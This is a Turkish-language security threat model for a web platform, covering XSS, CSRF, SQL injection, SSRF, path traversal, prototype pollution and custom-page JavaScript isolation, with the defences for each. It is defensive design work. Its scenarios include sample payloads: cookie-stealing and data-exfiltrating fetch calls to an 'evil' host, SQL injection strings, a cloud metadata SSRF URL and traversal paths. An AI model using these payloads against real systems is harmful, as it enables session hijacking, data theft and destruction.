# S. SECURITY THREAT MODEL

Her tehdit için: **saldırı senaryosu → koruma katmanları → tespit → artık risk**.

---

## S.1 XSS (Cross-Site Scripting)

**Senaryo:** Saldırgan ticket mesajına `<script>fetch('//evil/'+document.cookie)</script>` yazar; destek ajanı mesajı açtığında oturumu çalınır.

**Koruma**
| Katman | Önlem |
|---|---|
| Girdi | Şema doğrulaması, uzunluk sınırı, beklenen tip |
| Depolama | Ham veri saklanır (çıktıda kaçış yapılır — çift kaçış hatası önlenir) |
| Çıktı | EJS `<%= %>` **varsayılan**; `<%- %>` kullanımı lint kuralıyla işaretlenir ve gerekçe ister |
| HTML gereken alanlar | Allowlist tabanlı sanitizasyon (etiket + attribute + protokol) |
| Cookie | `httpOnly` → JS cookie'yi okuyamaz |
| CSP | `script-src 'self' 'nonce-…'` → inline script çalışmaz |
| URL alanları | `javascript:`, `data:text/html` protokolleri reddedilir |
| JSON gömme | `</script>` ve `<!--` dizileri kaçırılır |

**Tespit:** CSP raporlama endpoint'i, `SUSPICIOUS_REQUEST` güvenlik olayı.
**Artık risk:** Custom Page'lerde kullanıcı JS'i **kasten** çalışır → bkz. S.19 (izolasyon).

---

## S.2 CSRF (Cross-Site Request Forgery)

**Senaryo:** Giriş yapmış admin, saldırganın sayfasını ziyaret eder; sayfadaki gizli form `POST /admin/users/:uid/roles` isteğiyle saldırgana Super Admin verir.

**Koruma**
- Tüm `POST/PUT/PATCH/DELETE` session isteklerinde CSRF token (senkronizasyon token deseni + oturuma bağlı).
- Token her oturumda üretilir, formda gizli alan ve AJAX'ta `X-CSRF-Token` header'ı.
- `SameSite=Lax` cookie → üçüncü taraf POST'larda cookie gitmez.
- `Origin`/`Referer` doğrulaması (ikinci savunma).
- Token karşılaştırması sabit zamanlı.
- API Key ile gelen istekler CSRF'e tabi değildir (cookie kullanmaz), **ama cookie ile gelen API isteği tabidir**.
- Token geçersizse `419` + `CSRF_FAILED` güvenlik olayı.

**Artık risk:** `SameSite=Lax` OAuth için gereklidir; `Strict` daha güvenlidir ama callback'i kırar. Token bu boşluğu kapatır.

---

## S.3 SQL Injection

**Senaryo:** `/admin/users?sort=name; DROP TABLE users--` ya da login formunda `' OR 1=1--`.

**Koruma**
| Katman | Önlem |
|---|---|
| Repository | **Yalnız parameterized query.** String birleştirme yasak, lint ile denetlenir |
| Tablo/kolon adları | Parametre olamaz → **allowlist** (sort, filter alanları) |
| `LIKE` | Kullanıcı girdisindeki `%` ve `_` kaçırılır |
| `IN (…)` | Dinamik placeholder üretimi, değer birleştirme yok |
| Sayısal alanlar | Şemada tip zorlaması |
| DB kullanıcısı | En az yetki (DDL yetkisi yalnız migration kullanıcısında) |
| Hata mesajı | SQL hatası kullanıcıya **hiç** dönmez; Error ID döner |

**Mevcut koddaki risk:** `/sql` admin ekranı serbest SQL çalıştırıyor. Yeni platformda bu ekran **yoktur** (bkz. T-18).
**Tespit:** `DatabaseError` sıçraması, `SUSPICIOUS_REQUEST`.

---

## S.4 SSRF (Server-Side Request Forgery)

**Senaryo:** Saldırgan webhook URL'sini `http://169.254.169.254/latest/meta-data/iam/…` yapar; sunucu bulut kimlik bilgilerini saldırgana POST eder.

**Koruma:** N.6'daki tam liste — şema/port kontrolü, DNS çözümleme, private/loopback/link-local/CGNAT IP bloğu, çözülmüş IP'ye bağlanma, redirect'te tekrar doğrulama, maks 3 redirect.

**Kapsam:** Webhook URL'leri, harici görsel/import URL'leri, OAuth discovery, rapor veri kaynağı URL'leri, avatar URL'i.

**Tespit:** `SSRF_BLOCKED` (CRITICAL) — her oluşumda admin bildirimi.
**Artık risk:** İç ağda meşru webhook hedefi gerekiyorsa allowlist ile açılır; bu bilinçli ve audit'li bir istisnadır.

---

## S.5 Path Traversal

**Senaryo:** `GET /pages/hakkimizda/asset/../../../Datas/Databases/Main.db` ya da yükleme sırasında `filename = "../../App.js"`.

**Koruma**
```
resolveSafe(base, userInput):
  1. Null byte kontrolü (\0 → reddet)
  2. URL decode (çift kodlama: %252e%252e)
  3. path.normalize
  4. path.resolve(base, normalized)
  5. Sonuç base ile başlıyor mu? Hayır → PathTraversalError
  6. Symlink çözümlemesi sonrası tekrar 5
```
- Yüklenen dosya adı **hiç kullanılmaz**; rastgele ad üretilir, orijinal ad yalnız DB'de metin olarak durur.
- `Datas/` static olarak servis edilmez; dosyalar yalnız yetki kontrolünden geçen controller üzerinden akar.
- `Public/` altında dizin listeleme kapalı.

**Tespit:** `PATH_TRAVERSAL_ATTEMPT` (CRITICAL).

---

## S.6 Zip Slip

**Senaryo:** Yedek/import ZIP'i içinde `../../../App.js` yollu giriş; açılınca uygulama dosyası ezilir.

**Koruma**
- Her arşiv girişinin yolu çıkarmadan **önce** `resolveSafe` ile doğrulanır.
- Mutlak yol (`/`, `C:\`) reddedilir.
- Symlink ve hardlink girişleri reddedilir.
- Çıkarma **geçici dizine** yapılır, doğrulandıktan sonra hedefe taşınır.
- Dosya izinleri arşivden alınmaz, sabit uygulanır.

---

## S.7 Zip Bomb

**Senaryo:** 42 KB'lık ZIP açılınca 4.5 PB olur; disk dolar, sunucu düşer.

**Koruma**
| Kontrol | Limit (Settings) |
|---|---|
| Toplam açılmış boyut | `ARCHIVE.MAX_UNCOMPRESSED_BYTES` |
| Dosya sayısı | `ARCHIVE.MAX_FILE_COUNT` |
| Sıkıştırma oranı | `ARCHIVE.MAX_RATIO` (örn. 100:1 üstü şüpheli) |
| İç içe arşiv derinliği | `ARCHIVE.MAX_DEPTH` (varsayılan 1 — arşiv içinde arşiv yok) |
| Tek dosya boyutu | `ARCHIVE.MAX_ENTRY_BYTES` |

Çıkarma **akış hâlinde** yapılır; limit aşıldığı anda durdurulur ve geçici dosyalar silinir. Boyut kontrolü arşiv başlığındaki beyana değil, **gerçek yazılan bayta** göre yapılır (başlık yalan söyleyebilir).

---

## S.8 Brute Force

**Senaryo:** Saldırgan yaygın parola listesiyle 10.000 deneme yapar.

**Koruma:** K.6'daki çok boyutlu sayaç (IP, e-posta, kullanıcı, cihaz), kademeli reCAPTCHA, artan kilit süresi, güçlü parola politikası, Argon2id/bcrypt maliyet ayarı, 2FA.

**Credential stuffing (sızmış parola listesi):** Aynı sayaçlar + yeni cihaz/konum bildirimi + (opsiyonel) sızmış parola kontrolü.
**Password spraying (çok hesaba az deneme):** Hesap bazlı sayaç yetmez; **IP bazlı toplam başarısız deneme** sayacı bunu yakalar.

**Tespit:** `LOGIN_FAILED` yoğunluğu, `LOGIN_BLOCKED`, IP kırılımlı grafik.

---

## S.9 Session Hijacking

**Senaryo:** Saldırgan XSS, ağ dinleme veya paylaşılan bilgisayardan session token'ı ele geçirir.

**Koruma**
| Vektör | Önlem |
|---|---|
| XSS ile çalma | `httpOnly` cookie |
| Ağ dinleme | HTTPS + HSTS + `secure` cookie |
| Session fixation | Login'de yeni oturum, eski yok edilir |
| Uzun süreli çalıntı token | Idle + absolute timeout |
| Yetki yükseltmede | Rotation |
| Paylaşılan bilgisayar | Aktif oturumlar ekranı + uzaktan revoke |
| DB sızıntısı | Token DB'de **hash'li** — sızan hash ile oturum açılamaz |
| Parola değişimi sonrası | Tüm oturumlar revoke |

**Tespit:** IP/User-Agent'ın oturum ortasında sert değişimi → `SUSPICIOUS_REQUEST` (politikaya göre revoke).
**Artık risk:** IP tabanlı bağlama mobil kullanıcıları (şebeke değişimi) etkiler; bu yüzden varsayılan olarak uyarı üretir, otomatik revoke etmez.

---

## S.10 Privilege Escalation

**Senaryo A (dikey):** Normal kullanıcı `POST /admin/users/:uid/roles` ile kendine Super Admin verir.
**Senaryo B (yatay):** Kullanıcı `/account/tickets/1042` ile başkasının ticket'ını okur.
**Senaryo C (mass assignment):** Profil güncellemede `{"isAdmin": true}` gönderir.

**Koruma**
- Varsayılan DENY + Service katmanında nihai kontrol (C.7).
- C.6'daki 7 escalation kuralı — özellikle "sahip olmadığını veremezsin" ve "kendine veremezsin".
- Yatay erişimde kaynak sahipliği/yetkisi **her zaman** sorgulanır; id'nin tahmin edilebilirliğine güvenilmez.
- Mass assignment: repository `FILLABLE` allowlist'i (S.12).
- Son Super Admin koruması (K.8).
- API Key: sahip yetkisiyle kesişim.

**Tespit:** `PRIVILEGE_ESCALATION_ATTEMPT` (CRITICAL) — her oluşumda admin bildirimi + audit.

---

## S.11 Prototype Pollution

**Senaryo:** `POST /api/v1/users` gövdesinde `{"__proto__": {"isAdmin": true}}`; kütüphane derin birleştirme yaparken `Object.prototype` kirlenir ve **tüm** nesneler `isAdmin: true` olur.

**Koruma**
- JSON parse sonrası `__proto__`, `constructor`, `prototype` anahtarları **reddedilir** (özyinelemeli tarama) → `400` + güvenlik olayı.
- Şema doğrulaması: yalnız tanımlı alanlar geçer, gerisi düşürülür.
- Derin birleştirme (`deepMerge`) fonksiyonu bu anahtarları atlar; hazır kütüphane kullanılacaksa güvenli sürüm doğrulanır.
- Sözlük olarak kullanılan nesnelerde `Object.create(null)` veya `Map`.
- JSON derinlik ve anahtar sayısı sınırı.

---

## S.12 Mass Assignment

**Senaryo:** `POST /account/profile` gövdesine `role_id`, `status`, `created_by`, `email_verified_at` eklenir.

**Koruma**
```
Request body
   ↓ Validate(schema)         → şema dışı alanlar DÜŞÜRÜLÜR
   ↓ Controller               → yalnız şemadan çıkan nesne
   ↓ Service                  → iş kuralına göre alan seçimi
   ↓ Repository FILLABLE      → son allowlist
   ↓ SQL                      → yalnız izinli kolonlar
```
Üç ayrı allowlist bilinçli tekrardır. Hassas alanlar (`status`, `roles`, `password_hash`, `email_verified_at`, `created_by`, `two_factor_enabled`) hiçbir `FILLABLE` listesinde yoktur; yalnız özel servis metodlarıyla ve ayrı yetkiyle değişir.

---

## S.13 Replay Attack

**Senaryo:** Saldırgan geçerli bir webhook isteğini yakalar ve 1000 kez tekrar gönderir; alıcı sistemde 1000 kayıt oluşur.

**Koruma**
| Alan | Önlem |
|---|---|
| Webhook | Timestamp imzada + 5 dk pencere + delivery ID idempotency |
| API | `Idempotency-Key` (yan etkili POST'larda) |
| Form | CSRF token tek oturumluk; kritik formlarda tek kullanımlık nonce |
| OAuth | `state` + PKCE + `nonce`, tek kullanımlık |
| Parola sıfırlama / e-posta doğrulama | Token tek kullanımlık (`used_at`) + süreli |
| 2FA kodu | Kullanılan kod penceresi tekrar kabul edilmez |

---

## S.14 Webhook Attack

**Senaryo A:** Saldırgan alıcıya sahte "ödeme onaylandı" webhook'u gönderir.
**Senaryo B:** Saldırgan webhook'u iç servise yönlendirir (SSRF).
**Senaryo C:** Yavaş yanıt veren endpoint tanımlayıp worker'ları tüketir.

**Koruma:** HMAC-SHA256 imza (A) · SSRF doğrulaması (B) · timeout + ayrı kuyruk + auto-disable (C) · HTTPS zorunlu · secret rotasyonu · payload'da hassas veri yok · yanıt gövdesi kırpma · webhook oluşturma `webhooks.manage` + re-auth + audit.

---

## S.15 API Abuse

**Senaryo:** Geçerli API Key ile saniyede 1000 istek; veri kazıma veya kaynak tüketimi.

**Koruma**
- Çok katmanlı rate limit (IP + key + kullanıcı + endpoint).
- Pagination zorunlu ve `perPage` clamp'li → tek istekte tüm veri çekilemez.
- Key bazlı IP allowlist (opsiyonel).
- Key süre sonu (`expires_at`) ve anında iptal.
- Kullanım izleme + anomali uyarısı (`api_requests` üzerinden).
- Ağır endpoint'ler (export) job'a devredilir ve ayrı, sıkı limitlidir.
- Yetki kesişimi → key sahibinden fazlasını yapamaz.

**Tespit:** `RATE_LIMIT_TRIGGERED` yoğunluğu, key bazlı kullanım grafiği.

---

## S.16 File Upload Abuse

**Senaryo A:** `.jpg` uzantılı ama içeriği PHP/JS olan dosya yüklenip çalıştırılmaya çalışılır.
**Senaryo B:** Polyglot dosya (hem geçerli GIF hem geçerli HTML).
**Senaryo C:** Diski doldurma.

**Koruma**
| Kontrol | Detay |
|---|---|
| Uzantı | Allowlist (blocklist değil) |
| MIME | İstemci beyanı **güvenilmez**; sunucuda tespit |
| Magic byte | Dosya içeriğinin ilk baytları beklenen türle uyuşmalı |
| Uzantı ↔ içerik | Çelişki varsa reddet |
| Boyut | Dosya başına + istek başına + kullanıcı kotası |
| Dosya adı | Kullanıcı adı **kullanılmaz**; rastgele ad + izinli uzantı |
| Depolama | `Datas/Uploads/` — **static servis edilmez**, `Public/` dışında |
| Servis | `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff` + sabit `Content-Type` |
| Çalıştırma | Yükleme dizininde çalıştırma izni yok (dosya sistemi/IIS seviyesinde) |
| Görsel | Yeniden kodlama (re-encode) → gömülü içerik yok olur |
| SVG | Varsayılan **reddedilir** (XSS taşıyıcısı); gerekliyse sıkı sanitizasyon |
| Arşiv | S.6 + S.7 |
| Antivirüs | (opsiyonel, T'de) |

**Tespit:** `FILE_UPLOAD_REJECTED` yoğunluğu.

---

## S.17 DoS (Denial of Service)

**Senaryo:** Ağır endpoint'lere yoğun istek, devasa body, yavaş POST (slowloris), pahalı regex, sınırsız liste sorgusu.

**Koruma**
| Vektör | Önlem |
|---|---|
| İstek seli | Rate limit (IP/kullanıcı/endpoint) + reverse proxy limiti |
| Büyük body | `API.MAX_BODY_BYTES` (parse öncesi) |
| Yavaş istek | Request timeout + proxy seviyesinde header/body timeout |
| Pahalı sorgu | Query timeout + pagination clamp + index disiplini |
| ReDoS | Regex'ler basit tutulur; kullanıcı girdisinden regex **üretilmez**; girdi uzunluğu sınırlı |
| Dosya yükleme | Boyut + sayı + kota |
| Job kuyruğu doldurma | Kullanıcı başına kuyruk limiti + rate limit |
| Socket | Bağlantı/IP + mesaj/dk + mesaj boyutu |
| Zip bomb | S.7 |
| Log/disk doldurma | Rotasyon + retention + disk eşik uyarısı |
| Bellek | Streaming (büyük dosya belleğe alınmaz) |

**Artık risk:** Dağıtık DoS (DDoS) uygulama katmanında çözülemez; ağ/CDN seviyesinde ele alınır.

---

## S.18 Information Disclosure

**Senaryo:** Hata sayfası stack trace ve DB yolunu gösterir; saldırgan iç yapıyı öğrenir.

**Koruma**
| Sızıntı yolu | Önlem |
|---|---|
| Hata sayfası | Yalnız Error ID + jenerik mesaj; stack trace sadece `system.debug` |
| API hatası | Standart zarf; iç detay yok |
| HTTP header | `X-Powered-By` kaldırılır, `Server` maskelenir |
| Dizin listeleme | Kapalı |
| Kaynak dosyalar | `Views/` static kök dışında (**mevcut kodda içinde — düzeltiliyor**) |
| Database | `Datas/Databases/` erişilemez; `web.config`/proxy kuralı ile de engellenir |
| Yedekler | `Datas/Backups/` erişilemez; indirme yetki + re-auth ister |
| `.env`, `.git` | Servis edilmez, proxy seviyesinde de bloklanır |
| Kaynak varlığı | Yetkisiz erişimde `404` (403 değil) |
| Kullanıcı varlığı | Enumeration koruması (K.7) |
| Zamanlama | Sabit süreli karşılaştırmalar |
| Log/audit | Redaction |
| Debug Center | `system.debug` yetkisi; komut yetkisizde tanınmaz |
| Sürüm bilgisi | Bağımlılık sürümleri istemciye sızmaz |
| Kaynak haritası | Production'da source map yayımlanmaz |

---

## S.19 Custom Page / Custom JavaScript İzolasyonu

Bu, platformun **en yüksek riskli** özelliğidir ve ayrı ele alınmalıdır.

**Senaryo:** `pages.design` yetkisi olan bir içerik editörü, sayfaya `fetch('/api/v1/users').then(r=>r.json()).then(d=>fetch('//evil/',{method:'POST',body:JSON.stringify(d)}))` yazar. Sayfayı açan **her admin**, kendi oturumuyla bu isteği çalıştırır ve veri dışarı sızar.

**Koruma katmanları**
| Katman | Önlem |
|---|---|
| Yetki | `pages.design` **tehlikeli yetkidir**; re-auth ister, az kişiye verilir, her değişiklik audit'e yazılır |
| Origin izolasyonu | Custom page **ayrı origin/subdomain**'de servis edilir → oturum cookie'sine erişemez |
| iframe sandbox | `sandbox="allow-scripts"` (allow-same-origin **verilmez**) |
| CSP | Profil B: `connect-src 'none'`, `form-action 'none'`, `default-src 'none'` |
| Sunucu | Custom JS **Node.js'te asla çalıştırılmaz** — `eval`, `new Function`, `vm`, template içinde JS yok |
| Depolama | Dosya olarak saklanır, sunucuda yorumlanmaz |
| Versiyon | Her değişiklik versiyonlanır → kötü niyetli değişiklik geri alınabilir ve kim yaptı bellidir |

> **Bu, T-03'te karar bekleyen maddedir.** Origin izolasyonu ayrı bir subdomain (örn. `pages-content.example.com`) ve ek DNS/sertifika gerektirir. Bu yapılmazsa, custom page JS'i ana origin'de çalışır ve yukarıdaki senaryo **gerçekleşebilir** — CSP `connect-src 'none'` bunu büyük ölçüde engeller ama tek savunma hattı olarak yeterli sayılmamalıdır.

---

## S.20 Tehdit → Koruma Özet Matrisi

| # | Tehdit | Birincil savunma | İkincil | Tespit |
|---|---|---|---|---|
| 1 | XSS | Çıktı kaçışı | CSP + httpOnly | CSP raporu |
| 2 | CSRF | Token | SameSite + Origin | `CSRF_FAILED` |
| 3 | SQL Injection | Parameterized | Allowlist | `DatabaseError` |
| 4 | SSRF | IP/DNS doğrulama | HTTPS zorunlu | `SSRF_BLOCKED` |
| 5 | Path Traversal | `resolveSafe` | Rastgele dosya adı | `PATH_TRAVERSAL_ATTEMPT` |
| 6 | Zip Slip | Giriş yolu doğrulama | Geçici dizin | Audit |
| 7 | Zip Bomb | Boyut/oran limiti | Akış kontrolü | Job hatası |
| 8 | Brute Force | Çok boyutlu limit | 2FA + reCAPTCHA | `LOGIN_FAILED` |
| 9 | Session Hijacking | httpOnly + HTTPS | Rotation + timeout | `SUSPICIOUS_REQUEST` |
| 10 | Privilege Escalation | Service kontrolü | Escalation kuralları | `PRIVILEGE_ESCALATION_ATTEMPT` |
| 11 | Prototype Pollution | Anahtar reddi | Şema | Güvenlik olayı |
| 12 | Mass Assignment | 3 katmanlı allowlist | — | Audit |
| 13 | Replay | Timestamp + nonce | Idempotency | Delivery log |
| 14 | Webhook Attack | HMAC | SSRF + timeout | Delivery log |
| 15 | API Abuse | Rate limit | Pagination clamp | `RATE_LIMIT_TRIGGERED` |
| 16 | File Upload | Magic byte | Static dışı depolama | `FILE_UPLOAD_REJECTED` |
| 17 | DoS | Limitler | Timeout | Health / trace |
| 18 | Information Disclosure | Hata soyutlama | Redaction | Audit |
| 19 | Custom Page JS | Origin izolasyonu | CSP + sandbox | Audit + versiyon |
